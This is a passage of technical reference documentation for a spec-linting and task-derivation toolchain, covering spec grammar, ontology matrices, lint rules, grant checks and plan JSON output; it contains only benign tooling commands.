# Spec format, lint rules, and plan schema

The mechanical contract shared by `assets/spec_lint.py` and
`assets/spec_to_tasks.py`. The template that satisfies it is
`references/spec-template.md`.

## Spec grammar

A spec is one markdown file:

- **Title**: an H1, conventionally `# Spec: <name>` (the `Spec:` prefix is
  stripped when the plan inherits the title).
- **Sections**: H2 headings, matched case-insensitively. Required, in any
  order: `Problem`, `Users`, `Goals`, `Non-goals`, `Constraints`,
  `Required truths`, `Requirements`, `Acceptance criteria`,
  `Open questions`. Extra sections are allowed and ignored by the tooling.
- **Constraint bullets** (in `## Constraints`, the Constrain step, always
  on): `- <ID> [<type>]: <statement>`. `<ID>` matches `(B|T|U|S|O)[0-9]+`
  (business, technical, UX, security, operational). `<type>` is
  `invariant`, `goal` or `boundary`.
- **Required-truth bullets** (in `## Required truths`, the Anchor step,
  always on): `- RT<n> [<status>]: <statement> (parent: <OUTCOME|RT<k>>;
  maps_to: <constraint ids>; reqs: <R ids>; confidence: <0..1>;
  check: <runnable check>)`. `<status>` is `SATISFIED`, `PARTIAL`,
  `NOT_SATISFIED` or `SPECIFICATION_READY`. `check:` MUST be the last
  field — everything after `check:` up to the final `)` is the check.
- **Requirement bullets** (in `## Requirements`): `- R<n>: <statement>`.
  Ids run R1..Rn in document order with no gaps or duplicates. Each
  statement is a single testable obligation containing `must` or `shall`.
  Optional trailing hint `[where: path/or/area]` — lifted into the derived
  task's Where field, stripped from its title. Optional trailing hint
  `[after: R<n>, ...]` — the requirement ids this one must follow; `R` is
  matched case-insensitively. It becomes the derived task's `depends_on`
  (mapped to the task(s) that cover each id) and is stripped from the
  title the same way `[where: ...]` is. Optional hint
  `[changes-tests: <path>, ...]` — the test files whose pinned behaviour this spec
  changes on purpose. It is stripped from the title. The workflow file
  (`workflow.py`) reads the paths from the spec as it was at the grant commit. At
  finish, those files keep the head's copy in the old-tests run, their test ids are
  not required to pass, and the protected rule lets them change. A hint inside an
  inline code span is prose, not a hint.
- **Runtime-proof hints** on a requirement, each stripped from the task title and
  ignored by the modal and vague-term rules: `[feature: <id>, ...]` (feature-map
  ids, lowercase kebab-case), `[proof: <observable predicate>]` (what an agent can
  drive and see when it works) and `[parallel-safe]` (independent of every other
  task). `[parallel-safe]` and `[after: ...]` are the two independence markers; a
  requirement carries at most one.
  The value of a `[proof: ...]` or a `[where: ...]` hint can hold one level of
  brackets, such as `clauses [null]` or `app/notes/[id]/page.tsx`. The hint ends at
  its own closing bracket.
- **Proof-tier hints** on a requirement, each stripped from the task title and
  ignored by the modal and vague-term rules: `[tier: <tier>]` (the weakest proof
  tier factory-conductor accepts: `proved`, `bounded`, `property` or `runtime`)
  and `[contract: <feature>:C<n>, ...]` (the feature-map contract clauses that
  tier applies to; the feature id is lowercase kebab-case, as in
  `[contract: notes-create:C1, notes-create:C2]`, and `<n>` starts at 1 with no
  leading zero). Each of the two hints needs the other on the same requirement:
  a `[tier: ...]` with no `[contract: ...]` names no clause to gate, so it fails.
- **Ontology hint** on a requirement (2.9.0): `[covers: <Name>.<variant> x
  <surface>, ...]`, the `## Ontology` matrix cells that the requirement covers.
  It is stripped from the task title, and its cells are added to the first
  verify step. See "Ontology section" below.
- **Verification** (optional `## Verification` section): one line
  `Verify skill: <repo-relative verify-<app> dir>`. Required whenever a
  requirement names a feature, because factory-conductor refuses a plan whose
  tasks name features without it.
- **Criterion bullets** (in `## Acceptance criteria`): `- R<n>: <check>`.
  At least one per requirement; a criterion may mention several ids
  (`covers R1 and R2`), and every id it mentions must exist. Write each
  check as something runnable: a command plus expected exit code/output, or
  an observation an outside party could make. Optional trailing hint
  `[cmd: <argv>]` (keyword matched case-insensitively): the command that
  proves the criterion, split like a shell line (`shlex`) but run as an argv,
  never through a shell. It must be the last thing on the bullet, parse, be
  non-empty, and follow the skill-contract command rule (C6): start with
  `{python}` rather than `python3`, or with a bare program name; no absolute
  paths; no placeholder but a leading `{python}` or `{skill_dir:<name>}`.
  It becomes the derived verify step's `command` and is stripped from its
  text; a token inside it (`grep R9 x`) is not a requirement reference.
  Example: `- R2: row parity holds. [cmd: {python} tests/compare_export.py fixtures/report.json]`.
  A test-runner filter (`cargo test <name>`, `pytest -k <name>`, `go test -run <name>`)
  exits 0 when it matches no test at all, so a misnamed or missing test passes as proof.
  Name the filter in the criterion's text as the test the executor has to write.
  factory-conductor fails a step whose runner reports that no test ran (cargo, go,
  unittest, jest/vitest, mocha), so a misnamed test sends the task back for repair instead
  of passing; with any other runner, pair the filter with a command that fails when the
  behaviour is absent.
  Optional in light and converged mode; `--unattended` requires it on every
  criterion.
- **Open questions**: the section must exist; its list may be empty.
- **Intake** (optional `## Intake` section, 2.6.0): one bullet per ops-intake
  item the spec answers, `- I<10 lowercase hex>` (a backticked id is fine).
  `assets/intake_request.py <envelope>` writes it from an `intake-item/v1`
  envelope. The plan payload carries the ids as `intake_items`.
- **External evidence** (optional `## External evidence (untrusted)` section,
  2.6.0): the item's quoted evidence, written by `intake_request.py`. Each
  entry has a label line (source, id and fetch time as code spans) and its own
  backtick fence, longer than any backtick run in the text. Inside a fence in
  this section, a `##` line is evidence, not a heading. A fence closes only on
  a line of the same character, at least as long, with nothing after it but
  whitespace. An unclosed fence runs to the end of the file, so the later
  sections go missing and the lint fails. `assets/idea_request.py` writes the
  same section for an idea spec. It holds the brief's fields, each assumption
  and each result as code spans, and each result's evidence in its own fence.
- **Idea** (optional `## Idea` section, 2.7.0): one bullet that names the
  idea-validation brief the spec builds, `- <slug>`. The slug is lowercase
  kebab-case (`[a-z0-9]` words joined by single hyphens), 64 characters at
  most. A backticked slug is fine. `assets/idea_request.py <envelope>` writes
  it from an `idea-brief/v1` envelope, together with `## Problem`, `## Users`
  and `## Open risks` (seeded as code spans from the brief) and the evidence
  section. When the human's `go` differs from the computed verdict, the
  skeleton has a `> **Override:**` line directly under the H1. When the
  envelope's `dropped_critical` list is not empty, a
  `> **Dropped critical assumptions:**` line follows (after the override line,
  if there is one). It names each assumption that was critical in an earlier
  registration and is demoted to normal, deleted or replaced now, with its
  statement as a code span and its reason. `idea_request.py` exits 2 when the
  payload contradicts itself: `decision.override` must equal "the computed
  verdict is not GO", `open_risks` must be exactly the ids that have not
  passed, and the computed verdict must follow from the critical statuses.
  The evidence section repeats those statements. The plan payload carries the
  slug as `ideas`.

**Full-loop sections** (Tension + Choose; required only under `--converged` /
`--unattended`, design spec §4). How to run the loop that fills them, the
pre-mortem and the decision sweep are in `references/unattended.md`:

- **Tension bullets** (in `## Tensions`): `- TN<n> [<type>]: <text>
  (between: <ids>; status: <resolved|accepted>; strategy:
  <Prioritize|Partition|Transform|Accept|Invalidate>; decision: D<k>)`.
  `<type>` is `trade_off`, `resource_tension` or `hidden_dependency`.
  `decision` is REQUIRED when `status: accepted` or `strategy: Accept`, and
  optional otherwise. The section may instead hold the single bullet
  `- none` when no tension exists.
- **Solution-option bullets** (in `## Solution options`): `- OPT-<LETTER>:
  <text> (complexity: <Low|Medium|High>; reversibility:
  <TWO_WAY|REVERSIBLE_WITH_COST|ONE_WAY>; satisfies: <RT ids>)`. 2-4
  options. Plus one non-bullet line: `Recommended: OPT-<LETTER> —
  <rationale>`. If the recommendation breaks a tie, append `(decision:
  D<k>)`.
- **Iteration bullets** (in `## Iterations`): `- I<n>: <what changed>`,
  numbered I1..In in order, with 1 ≤ n ≤ 5.
- **Decision bullets** (in `## Decisions`, unattended mode): `- D<n>:
  <question> -> <answer> (source: <where>)`. `→` is accepted in place of
  `->`, and the answer MUST be non-empty for unattended mode. A decision can
  end with a `[checked: <argv>]` hint after its `(source: ...)`: the command
  that shows the decision's claim about existing code holds. Every mode
  accepts the hint and checks it like a `[cmd: ...]` hint (it ends the
  decision, parses, is not empty and passes the C6 command rule). A
  `[checked:` in another place in the decision, outside a code span, fails.
  The lint does not run the command. The planner runs it with
  `forge.py gate-plan --time --cmd '<argv>'` and records the exit code in the
  grant summary (see `### --unattended` below). Give every decision that
  claims something about code a `[checked: <argv>]` command, with or without
  backticks, and give the argv a pathspec (`-- <file>`) so that it cannot
  match the spec's own text.

## Ontology section (`## Ontology`, 2.9.0)

The `## Ontology` section names the concepts of the change that have two or
more kinds, and the matrix of kinds and surfaces that the requirements must
cover. Examples of such concepts are backends, adapters, proxies, principal
kinds, tenants, providers, entry points and config surfaces. The section is
optional, but a spec without it gets a `WARN` line (see "When the section is
missing" below). The planner fills it in the Constrain step.

The parser is `assets/ontology_grammar.py`, a stdlib module that bug-autopsy
also vendors.

### Bullets

The section holds the single bullet `- none`, or bullets of these five forms.
Use `- none` when the change adds or touches no concept with two or more
kinds. Do not mix `- none` with other bullets.

- `- TERM <Name>: <definition> (identity: <key or n/a>; values: <v1 | v2 | ...>; standard: <citation or none>)`
  defines a term. `identity:` is required. `values:` and `standard:` are
  optional. When `values:` is present, the values are disjoint: write two or
  more, separated by ` | `, and do not repeat one.
- `- VARSET <Name>: <variant>, <variant>[, ...] over <surface>[, <surface> ...]`
  declares a completeness matrix: each variant on each surface is one cell. A
  VARSET needs two or more variants and one or more surfaces. `<Name>` is a
  TERM.
- `- NA <Name>.<variant> x <surface>: <reason>` marks one cell that does not
  apply, and gives the reason.
- `- INV<n>: <statement> (terms: <Name>, ...; kind: <kind>; reqs: R<k>, ...)`
  states an invariant. `<kind>` is one of `identity`, `cardinality`,
  `disjoint`, `order`, `ownership` or `completeness`. The ids are INV1..INVn,
  in order, with no gaps or duplicates.
- `- STD <Name>: <standard> (suite: <conformance suite or none>)` names the
  standard that a term follows. `<Name>` is a TERM.

A sixth form, `- USE <Name>`, imports a term from a durable ontology file.
See "Importing from a durable ontology" below.

A name is one token: a letter, then letters, digits, `_` or `-`. Names are
case-sensitive. A cell is written `<Name>.<variant> x <surface>`.

Each field list is found from the last `(identity:`, `(terms:` or `(suite:` on
the line, so a definition or a statement can hold its own parentheses.

### The `[covers: ...]` hint

A requirement covers matrix cells with the hint
`[covers: <Name>.<variant> x <surface>, ...]`. One requirement can cover more
than one cell, and more than one requirement can cover the same cell.

- `spec_to_tasks.py` removes the hint from the task title, as it does for
  `[where: ...]`.
- `spec_to_tasks.py` adds the cells to the end of the task's first verify step
  as ` Covers: <cell>, <cell>.`, in hint order, with duplicates removed. The
  reviewer then sees which cells the task must prove.
- `spec_to_tasks.py` also puts the same cells in the task's `cells` list
  (2.11.0), in `--json` output and in the task-plan/v1 envelope. Each cell is
  in canonical form: `<Name>.<variant> x <surface>`, with single spaces. The
  order is the hint order, and duplicates are removed. The task-plan/v1 schema
  defines `cells` as an optional list of strings. A task with no hint has no
  `cells` key, so its plan does not change.
- A `[covers: ...]` inside an inline code span is prose, not a hint. Both tools
  ignore it, and it stays in the title.

### Example

```markdown
## Ontology
- TERM Backend: a storage engine that holds the graph (identity: backend id; values: memory | file; standard: none)
- VARSET Backend: memory, file over reopen, query
- NA Backend.memory x reopen: a memory backend has no state to reopen
- INV1: Node order is the same on every backend (terms: Backend; kind: order; reqs: R1, R2)

## Requirements
- R1: Node order must survive a reopen of the file backend. [covers: Backend.file x reopen]
- R2: A query must return nodes in insert order on both backends. [covers: Backend.memory x query, Backend.file x query]
```

### Rules O1 to O6

`spec_lint.py` runs these rules in every mode: light, `--converged` and
`--unattended`. A `- none` section passes O1 and skips O2 to O6.

| # | Rule | Failure it catches |
|---|------|--------------------|
| O1 | Bullet grammar as above: each bullet starts with `TERM`, `VARSET`, `NA`, `INV<n>` or `STD`, or is the single `- none`; INV ids are INV1..INVn with no gaps or duplicates; TERM, VARSET and STD names are unique; `kind:` is from the closed set; each `[covers: ...]` entry is a cell | an ontology that the tools cannot parse |
| O2 | Every name in an INV's `terms:`, a VARSET, an STD, an NA line or a `[covers: ...]` hint is a TERM. Every variant and surface that an NA line or a hint names is in that name's VARSET | an undefined term, or a cell that is not in the matrix |
| O3 | Every cell of every VARSET is covered by one or more `[covers: ...]` hints, or has exactly one NA line. No cell is both covered and NA. A VARSET whose name fails O2 is skipped, so one bad name fails once | a completeness gap: a variant that nobody proved on a surface |
| O4 | Every INV names one or more known requirements in `reqs:`. A missing or empty `reqs:` fails, and so does an unknown id. Rule 5 then makes sure each of those requirements has a criterion | an invariant with no check |
| O5 | A TERM with `values:` has two or more distinct values, and no value repeats. A TERM with no `values:` passes | values that overlap, or a set with only one value |
| O6 | Every `USE` bullet resolves against the `--ontology <file>`: the name is a TERM there, and a subset names only variants and surfaces of that file's VARSET. See "Importing from a durable ontology" below | an import of a name, variant or surface that the durable ontology does not have |

### Importing from a durable ontology (`--ontology`, O6)

A repo can keep a durable ontology file, usually `docs/ontology.md`. It holds
the same bullets as the section: TERM, VARSET, NA, INV<n> and STD. Only the
ontology owner changes this file. A spec imports names from it with a sixth
bullet form, `USE`:

- `- USE <Name>` imports the TERM `<Name>`. It does not import the VARSET of
  `<Name>`, so no cell of the durable matrix becomes required.
- `- USE <Name>: <variant>[, ...] over <surface>[, ...]` imports the TERM and a
  subset of its VARSET. A subset can have one variant and one surface. O3 then
  applies only to the cells of the subset. Cover each of them with a
  `[covers: ...]` hint, or mark it with an NA line in the spec.

Run the lint with the file:

```bash
python3 "$SKILL_DIR/assets/spec_lint.py" --unattended --ontology docs/ontology.md spec.md
```

The `--ontology` flag and the mode flag can come in any order, before the
spec path.

Rules for imports:

- An imported name counts as a TERM for O2. An INV, a local VARSET or an STD
  in the spec can name it.
- A `[covers: ...]` hint can name only a cell of the imported subset. To cover
  a cell of a bare `USE <Name>`, change it to the subset form.
- A spec cannot fork a durable matrix. When the durable file has a VARSET for
  a name, a local VARSET with that name fails. Import a subset instead. When
  the durable file has no VARSET for the name, a local VARSET is allowed.
- A local TERM with the same name as an import is an O1 duplicate. So is a
  local VARSET with the same name as a subset import, and a second `USE`
  bullet for the same name.
- Only TERM and VARSET bullets are imported. The NA, INV and STD bullets of
  the durable file are not imported. Write the NA lines for your subset in the
  spec.
- A `USE` bullet with no `--ontology` flag fails. The message tells you to
  pass `--ontology <file>`.
- A name that is not a TERM in the file fails, and so does a variant or a
  surface that is not in the file's VARSET.
- A name that is only under the file's `## Proposed` heading fails. So does a
  subset of a VARSET that is only under `## Proposed`. A proposal is not an
  agreed term. Ask the ontology owner to move it out of
  `## Proposed`.

The durable file:

- Every bullet outside a fenced code block is an ontology bullet, except the
  bullets under `## Proposed`. Write prose as paragraphs, not as bullets.
- The bullets must pass O1, O2 and O5. A failure names the file path, for
  example `FAIL: O1: docs/ontology.md: ...`. The lint reports these failures
  also when the spec imports nothing.
- The file cannot hold a `USE` bullet.
- A missing or unreadable file (or a file that is not UTF-8) stops the lint
  with exit 2 and an `ERROR:` line on stderr.

Example. The durable file has a three-by-three matrix:

```markdown
## Ontology
- TERM Backend: a storage engine (identity: backend id; values: memory | file | remote)
- VARSET Backend: memory, file, remote over reopen, query, export
```

The spec imports a two-by-two subset, and covers its four cells. The other
five cells are not required:

```markdown
## Ontology
- USE Backend: memory, file over reopen, query

## Requirements
- R1: Node order must survive a reopen and a query on both backends. [covers: Backend.memory x reopen, Backend.file x reopen, Backend.memory x query, Backend.file x query]
```

### When the section is missing

A spec with no `## Ontology` section passes the lint, in every mode, including
`--unattended`. `spec_lint.py` prints exactly one `WARN:` line that tells you to
add the section. The reason: no lint can see whether a change has a second kind
of a concept. Only the planner can see that, in the Constrain step. A hard fail
on a missing section would also break every spec written before 2.9.0.

A section that is present but breaks O1 to O6 fails in every mode.

## Lint rules (`assets/spec_lint.py <spec.md>`)

| # | Rule | Failure it catches |
|---|------|--------------------|
| 1 | Required sections present and non-empty (`Open questions` may be empty) | spec skipped the thinking a section forces |
| 2 | Ids exactly R1..Rn, ordered, no gaps/duplicates | requirements silently dropped or forked |
| 3 | Every requirement contains `must`/`shall` | a wish posing as a requirement |
| 4 | Vague term with no metric in the same statement | unfalsifiable adjective ("fast", "robust", "user-friendly", "simple", "reliable", "scalable", "efficient", "seamless", "responsive", ...). A digit, `%`, `<=`, `>=`, `≤`, or `≥` in the statement licenses the word |
| 5 | Every requirement referenced by ≥1 criterion; no criterion references an unknown id | a requirement nothing can prove; a check proving nothing |
| 5a | Every id in a requirement's `[after: ...]` hint names a known requirement; the after-hints as a whole contain no cycle (message: "after: hints have a cycle") | a task ordered after a requirement that doesn't exist, or a dependency loop no schedule can satisfy |
| 5c | Every `[feature: ...]` id is lowercase kebab-case; a spec that names a feature has a `## Verification` section whose `Verify skill:` is a repo-relative `verify-<app>` path; no requirement is both `[parallel-safe]` and `[after: ...]` | a plan the evidence gate cannot run, or contradictory independence markers |
| 5f | A `[tier: ...]` hint names `proved`, `bounded`, `property` or `runtime`; every `[contract: ...]` entry is `<feature>:C<n>` in full, with a lowercase kebab-case feature id and `<n>` from 1 with no leading zero; a requirement with `[contract: ...]` also has `[tier: ...]`, and one with `[tier: ...]` also has `[contract: ...]` | a tier the evidence gate does not know, a clause id it cannot find, a clause list with no tier to gate it, or a tier with no clause to gate |
| 5b | A criterion's `[cmd: ...]` hint ends the criterion, holds no hidden or control character (Unicode `Cc`, `Cf`, `Zl`, `Zp`, `Co`, `Cs`, or a space other than U+0020; the message names each as `U+XXXX`; a TAB or a no-break space between words fails too, so separate words with plain spaces), parses with `shlex`, is non-empty, and passes the C6 command rule (the vendored `contract_check`) | a command no machine can run, or one that names an interpreter or an absolute path; a bidi override, zero-width space, ESC sequence or NUL that makes the line a human approves differ from what runs |
| 5d | Every `## Intake` bullet is an intake item id (`I` + 10 hex), the section names at least one, no id repeats, and the spec keeps its `## External evidence (untrusted)` section; an evidence section needs `## Intake` or `## Idea` | a plan that names an item ops-intake cannot find, so the item never closes; a deleted evidence block that silently switches the copy tripwire off |
| 5e | `## Idea` has exactly one bullet, a lowercase kebab-case slug of 64 characters or fewer, and the spec keeps its `## External evidence (untrusted)` section | a plan that names no idea, or two; a deleted evidence block that silently switches the copy tripwire off |
| 6 | Constraint grammar (`- <ID> [<type>]: ...`) and `<type>` is `invariant`/`goal`/`boundary`; no duplicate ID | a constraint the parser can't type or trace |
| 7 | Required-truth grammar, `<status>` one of the four values, `confidence` a number in `[0, 1]`, and a non-empty `check:` field | a truth with no falsifiable status, confidence, or way to verify it |
| 8 | Traceability: every constraint is named in some RT's `maps_to`; every RT names ≥1 known constraint and ≥1 known requirement (`reqs:`); every RT's `parent` is `OUTCOME` or another RT in this spec, and not itself | a constraint nobody anchors; a truth that traces to nothing |
| 9 | Every RT reaches OUTCOME through parent links (no dangling parent, no cycle) | a truth chain that never actually anchors at the outcome — including a cycle of otherwise-valid RTs (e.g. RT1 -> RT2 -> RT1) that a per-RT "parent is OUTCOME or another RT" check alone can't see |

Rules 6-9 are the Constrain + Anchor light pass (design spec §4): they run
on every spec, attended or unattended — only Tension and Choose (Solution
options, Iterations, convergence) are gated behind `--converged`.

### `--converged` (full loop: Tension + Choose + convergence)

Runs every light-pass rule above, plus:

| # | Rule | Failure it catches |
|---|------|--------------------|
| 10 | `## Tensions`, `## Solution options` and `## Iterations` are present | the full loop skipped a step |
| 11 | Tension grammar, `<type>` one of `trade_off`/`resource_tension`/`hidden_dependency`, `between:` names ≥2 known constraint ids, and every tension is `status: resolved` or cites a `decision: D<k>` (a `decision` referencing an unknown `D<k>` also fails) | a trade-off nobody actually resolved |
| 12 | Every required truth's status is `SATISFIED` or `SPECIFICATION_READY` | a spec that claims to converge with an open truth |
| 13 | Solution-option grammar, 2-4 options, each option's `satisfies:` naming at least one required truth and no unknown one (`OPT-X satisfies unknown truth RTn`), and a `Recommended: OPT-<LETTER>` line naming a known option | no real choice was made, or it's untraceable |
| 14 | The recommended option satisfies every required truth, and is the pragmatic choice: among the options that satisfy every RT, no other has a lower `(complexity rank, reversibility rank)` (Low 0 < Medium 1 < High 2; TWO_WAY 0 < REVERSIBLE_WITH_COST 1 < ONE_WAY 2). A tied alternative requires the Recommended line to cite a `(decision: D<k>)` | picking the fancier option when the simple one does the same job, with no accountability for a tie |
| 15 | `## Iterations` bullets are `I1..In` in order, no gaps/duplicates, and `n` ≤ 5 | a loop that never converges — the failing message says "iteration cap exceeded — stop and ask the user" |
| 16 | `## Open questions` has no bullets | convergence claimed while a question is still open |

Every `D<k>` referenced anywhere (a tension's `decision:` field, or the
Recommended line's `(decision: ...)`) must name a decision that exists in
`## Decisions`.

### `--unattended` (converged, plus the decision sweep)

Runs every `--converged` rule above, plus: `## Decisions` is present,
non-empty, its grammar is well-formed, and every decision's answer is
non-empty; every acceptance criterion carries a `[cmd: ...]` hint; the spec has a
`Verify skill:`; and every requirement carries `[feature: ...]`, a `[proof: ...]`
that is not only about tests, builds, CI or lint ("all tests pass", "the build is
clean", "it compiles" fail), and an independence marker. A requirement that cannot
state an observable predicate is not unattended work: plan it attended. A
grant exists only for runs a machine can prove: factory-conductor refuses a
plan with a null verify command at `init`. Three more checks apply only under
`--unattended`: the checked rule (5g) and the version-pin rule (5h) below, and
a `STALE:` line from the staleness check, which is a FAIL here.

**The checked rule (5g).** A decision with no `[checked: <argv>]` hint fails
when it cites, in backticks, a name that `git grep -w -F` finds in a tracked
file of the spec's repository. The spec itself and Markdown files do not
count. Only code-shaped names count: a name holds `_` or `.`, a hyphen between
two letters or digits, or camelCase; it has no whitespace and no `/`, does not
start with `-`, and has 3 or more characters. Plain words and bare `--flags`
are skipped. A dotted name is searched by its last part, or whole when that
part has fewer than 3 characters. The FAIL line names the decision, the cited
names and a file that holds them, and tells you to add a checked command. A
spec outside a git repository gets no finding. When the hint is in place,
run each checked command with verification-skill-forge's gate-plan:

```sh
python3 "$FORGE_DIR/assets/forge.py" gate-plan --time --cmd '<argv>' [--cmd '<argv>' ...] --root <repo>
```

`--cmd` takes the place of the plan envelope and needs `--time`. gate-plan
prints one `TIME: - <seconds>s <command> (exit <n>)` line for each command.
Record the exit code next to the decision in the grant summary. A non-zero
exit means the claim does not hold: correct the decision and its command.

The rule finds only backticked names, but a claim without backticks ("the
check reads only two refs") can be wrong too. Under `--unattended`, give every
decision that claims something about code a `[checked: <argv>]` command, with
or without backticks.
Give the argv a pathspec (`-- <file>`), so that it cannot match the spec's
own text, for example
`[checked: git grep -n -F -e "REFS = (" -- spec-first-planning/assets/installed_check.py]`.

**The planned-code note (2.15.0, `--unattended`, the CLI only).** A decision
with no `[checked: <argv>]` hint can cite, in backticks, a code-shaped name
whose search string (the checked rule's own string and search) no tracked
code holds. When the text of a requirement of the same spec holds that name
as a whole token (no letter, digit, `_` or `-` touches it on either side, and
it is not part of a dotted name), the name is planned code: a task of this
plan builds it. `spec_lint.py` prints one line for the decision:

```
NOTE: <decision id> cites <names>, which no tracked code holds yet and <requirement ids> name; once one is built, the checked rule fails this decision: add a [checked: <argv>] that holds after the merge, or write the names without backticks
```

The names are in the decision's order and the requirement ids in number
order. The note reuses the checked rule's search, so a name gets the note or
the checked rule's FAIL, never both. The note is not a FAIL, it does not
count as an issue (`lint()` adds it only to the `notes` list that the CLI
passes), and the survey does not print it. Act on it before the grant: once the task that builds the name merges,
the checked rule fails the decision.

**The version-pin rule (5h).** A requirement bumps a skill when its text says
that the skill's `SKILL.md` carries a version, its `[where: ...]` list names
that `<skill>/SKILL.md`, and the version is newer, number by number, than the
`metadata.version` that the SKILL.md holds now. Each file under the skill's
directory (tracked, or untracked and not ignored; binary files are skipped)
that holds the current version as a pin, and is not in the bumping
requirement's own where list, fails. This is the bumping-requirement pin rule
(2.14.0): a file that only another requirement's where list names still
fails, because the bumping requirement's task moves the version, so its own
task must move the pin. A pin is a quoted string that holds the version, plain
(`"1.4.0"` or `'1.4.0'`) or in the escaped pin form, with each dot written as
`\.` or `\\.` (`"1\.4\.0"` or `'1\\.4\\.0'`), as a regex pin in a test
writes it (2.13.0). Digits on either side inside the quotes do not match, so
`"11.4.0"` is not a pin of 1.4.0. The FAIL line names the requirement, both
versions and each file; its text still says the files "are in no
requirement's [where: ...] list". Add each file to the bumping requirement's
where list, so that its task moves the pin with the version. A version that is not newer, a SKILL.md with
no version and a spec outside a git repository get no finding.

**Recipe pins (2.13.0).** A recipe is a file under a
`.claude/skills/*/features/` directory. A recipe is an owner edit, so it never
fails the version-pin rule. For each bump, each tracked recipe that holds the
current version in either pin form or in prose, and that contains the skill's
directory name or sits under `.claude/skills/<skill>/features/` for that same
directory name (the own-folder recipe, 2.14.0), prints one line:

```
PIN-RECIPE: <file> pins "<old>" for <skill>; recipes are owner edits: ask the owner to update it
```

A prose version (2.14.0) is the plain dotted version with no digit or dot
before it and no digit, or dot and digit, after it (the regex
`(?<![\d.])<v>(?!\.?\d)`). A full stop that ends a sentence still counts:
"carries version 1.8.1." gives the line. "11.8.1" and "1.8.1.1" are not
1.8.1. A skill file that names its version in prose is documentation, so the
prose form applies to recipes only.

The line is not a FAIL, and the lint can still pass. Do not edit the recipe:
give the line to the owner.

**The copy tripwire (advisory).** When a `[cmd: ...]` hint shares 12 or more
characters with the `## External evidence (untrusted)` section (both sides
NFKC normalised, case folded and whitespace normalised; the command is checked
as written and as its argv joined with spaces; the note shows the folded text), `spec_lint.py` prints `NOTE: acceptance criterion [cmd: ...] copies
untrusted evidence: <the text as a code span>: '<criterion>'`. The lint still
passes, because a bug report often names the failing test and an honest check
reuses it. The tripwire is not the boundary: the human's approval of every
`CHECK_COMMAND:` line is.

### The staleness check (installed skills, every mode)

When the spec is in a git repository, `spec_lint.py` (the CLI, not `lint()`)
runs `assets/installed_check.py`. For each installed skill whose frontmatter
name matches a top-level skill directory on the default branch
(read with `git show`, never the work tree), it
compares the frontmatter `metadata.version` number by number, so 2.10.0 is
newer than 2.9.0.

- The default branch is the target of `refs/remotes/origin/HEAD` when that
  symbolic ref exists and resolves to a commit, else the first of
  `origin/main`, `main`, `origin/master` and `master` that resolves (2.13.0).
  The lookup uses local git only (`git symbolic-ref`), never a fetch. Each
  `STALE:` line names the ref that was used.
- It reads installed skills only from the user and plugin skill roots, or
  from the directories in `SPEC_LINT_SKILL_ROOTS` (split on the path
  separator) when that variable is set. It never reads a root inside the
  repository. An empty `SPEC_LINT_SKILL_ROOTS` turns the check off, so test
  suites, evals and A/B probes do not depend on the machine's installs.
- An older copy prints `STALE: <name> installed <v> at <path> is older than
  <ref> <v>; reinstall it from the repository`. The light and converged
  passes still exit 0. Under `--unattended` the same text is a `FAIL:`, and
  `write_grant.py` refuses the grant with it.
- An unknown comparison (no `origin/HEAD`, `origin/main`, `main`,
  `origin/master` or `master` ref, or a version that does not parse) prints
  one `NOTE:` and is never a finding.
- A copy that is the same or newer prints nothing.

Output: one `FAIL: ...` line per issue, one `STALE: ...` line per older installed
skill outside `--unattended`, one `PIN-RECIPE: ...` line per recipe pin under
`--unattended` (never an issue), one `NOTE: ...` line per tripwire hit or unknown
installed-skill comparison, one
`WARN: ...` line when the spec has no `## Ontology` section (advisory; the lint can
still pass), final `LINT_RESULT: PASS (...,
mode=<mode>)` or `LINT_RESULT: FAIL (n issue(s), mode=<mode>)`. Exit 0 iff
clean; 1 on any lint failure; 2 on bad usage, or an unreadable spec or
`--ontology` file.

CLI: `spec_lint.py [--converged|--unattended] [--ontology <file>] <spec.md>` — at most one mode
flag, given before the path; omitting it runs the light pass (the default,
backward-compatible `lint(text)` mode). Programmatically,
`lint(text, mode="light"|"converged"|"unattended")`.

### The survey (`--survey <root>`, 2.13.0)

`spec_lint.py --survey [--converged|--unattended] [--ontology <file>] <root>`
lints, in the given mode (light when neither flag is given), every tracked
Markdown file of the git repository at `<root>` that has each of the headings
`## Requirements`, `## Acceptance criteria`, `## Required truths` and
`## Decisions` exactly once as a whole line, in path order. Output:

```
SURVEY: <path>: <line>
SURVEY_RESULT: <s> spec(s), <f> with findings, <n> line(s)
```

One `SURVEY:` line for each `FAIL:` line of a spec (`<path>` is relative to
the repository top), then the `SURVEY_RESULT:` line.

**The single STALE survey line (2.14.0).** An installed-copy stale line is the
same for every spec. The survey prints each distinct one, plain `STALE:` or
the `--unattended` form `FAIL: STALE:`, once, under the first spec that
printed it, and counts it once. `<f>` and `<n>` count only the `SURVEY:`
lines printed, so a later spec whose only finding is the shared stale line,
under `--unattended` too, no longer counts in "with findings". It exits 0
whatever the lint results are, and 2 when `<root>` is not in a git
repository. The survey is a planning tool. It is not part of `make gate`.

**The replay rule.** A new or changed lint rule can fail specs that passed
before. A requirement that adds or changes a lint rule carries an acceptance
criterion that compares the survey on the base and on the head of the change,
and the planner reviews each new line before the rule goes into a spec. Run
the survey before a release of the planner and after each change to a lint
rule. Set `SPEC_LINT_SKILL_ROOTS` empty when you compare two trees, so that
the machine's installs do not add `STALE:` lines.

## Task derivation (`assets/spec_to_tasks.py <spec.md> [--json]`)

One task per requirement, in requirement order, ids T1..Tm. A task is
derivable **only** from a requirement with at least one acceptance
criterion — the criteria become the task's verify steps. Splitting a large
task into several (all pointing at the same requirement id) is a human/agent
review step, not the compiler's job.

Default output: markdown plan (per task: Satisfies / Where / Verify
checklist; then a coverage table and, when needed, an Uncovered
requirements section), followed by machine lines:

```
COVERAGE: R1 -> T1
UNCOVERED: R2
TASKS_RESULT: PASS|FAIL (k/n requirements covered by m task(s))
```

`--json` prints only:

```json
{
  "tasks": [
    {"id": "T1", "requirement_ids": ["R1"], "title": "...",
     "verify": "criterion 1; criterion 2", "where": "web/reports/",
     "depends_on": ["T0"],
     "verify_commands": [["{python}", "-m", "pytest", "-k", "rows"], null]}
  ],
  "coverage": {"R1": ["T1"], "R2": []},
  "uncovered": ["R2"]
}
```

`features`, `predicate` and `independence` (`"parallel-safe"`, or the task ids of
its `[after: ...]` hint) appear only when the requirement carried those hints. In the
same way, `min_tier` (a string) appears only with a `[tier: ...]` hint and `clauses`
(a list of `<feature>:C<n>` strings) only with a `[contract: ...]` hint, and
`cells` (a list of canonical cells) only with a `[covers: ...]` hint. The
plan payload gains `verification: {"skill": <path>}` when the spec has a
